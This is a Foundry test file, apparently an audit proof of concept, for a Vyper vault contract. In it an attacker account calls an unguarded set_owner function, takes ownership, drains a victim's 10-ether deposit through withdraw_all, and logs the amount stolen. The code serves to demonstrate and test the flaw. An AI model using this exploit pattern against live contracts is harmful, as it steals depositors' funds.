// SPDX-License-Identifier: MIT
pragma solidity 0.8.34;

import {Test, console2} from "forge-std/Test.sol";

interface IVault {
    function owner() external view returns (address);
    function deposit() external payable;
    function pause() external;
    function set_owner(address) external;
    function withdraw_all() external;
}

contract VaultPoC is Test {
    IVault vault;
    address deployer = address(this);
    address victim = address(0xA11CE);
    address attacker = address(0xBAD);

    function setUp() public {
        vault = IVault(vm.deployCode("Vault.vy"));
        vm.deal(address(vault), 0); // clear the test env's residual balance on the CREATE address
        vm.deal(victim, 10 ether);
        vm.prank(victim);
        vault.deposit{value: 10 ether}();
    }

    /// Any account calls the unguarded `set_owner`, becomes owner, and drains the vault.
    function test_accessControl_anyoneSeizesOwnershipAndDrains() public {
        assertEq(vault.owner(), deployer, "owner starts as deployer");
        assertEq(address(vault).balance, 10 ether, "vault funded by victim");

        vm.prank(attacker);
        vault.set_owner(attacker);
        assertEq(vault.owner(), attacker, "attacker seized ownership");

        uint256 before = attacker.balance;
        vm.prank(attacker);
        vault.withdraw_all();

        assertEq(address(vault).balance, 0, "vault drained");
        assertEq(attacker.balance - before, 10 ether, "attacker took the deposit");
        console2.log("victim deposited (wei):", uint256(10 ether));
        console2.log("attacker stole   (wei):", attacker.balance - before);
    }
}
